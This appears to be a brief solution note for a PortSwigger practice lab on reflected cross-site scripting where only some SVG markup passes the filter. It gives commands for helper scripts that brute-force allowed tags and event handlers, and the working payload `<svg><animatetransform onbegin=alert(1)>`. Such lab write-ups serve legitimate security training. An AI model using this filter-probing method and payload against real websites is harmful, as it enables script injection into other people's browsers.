# Reflected XSS with some SVG markup allowed

https://portswigger.net/web-security/cross-site-scripting/contexts/lab-some-svg-markup-allowed

## Exploit

1. `python -m lib.xss.bruteforce <lab-url>` prints the tags that are not blocked and, per tag, the event handlers that are not blocked (expect `<svg>`, `<animatetransform>` and `onbegin`).
2. `python -m lib.xss.fire <lab-url> --context svg-onbegin` fires `<svg><animatetransform onbegin=alert(1)>` (onbegin fires on load, no interaction).
2. Load the printed URL in the lab browser.
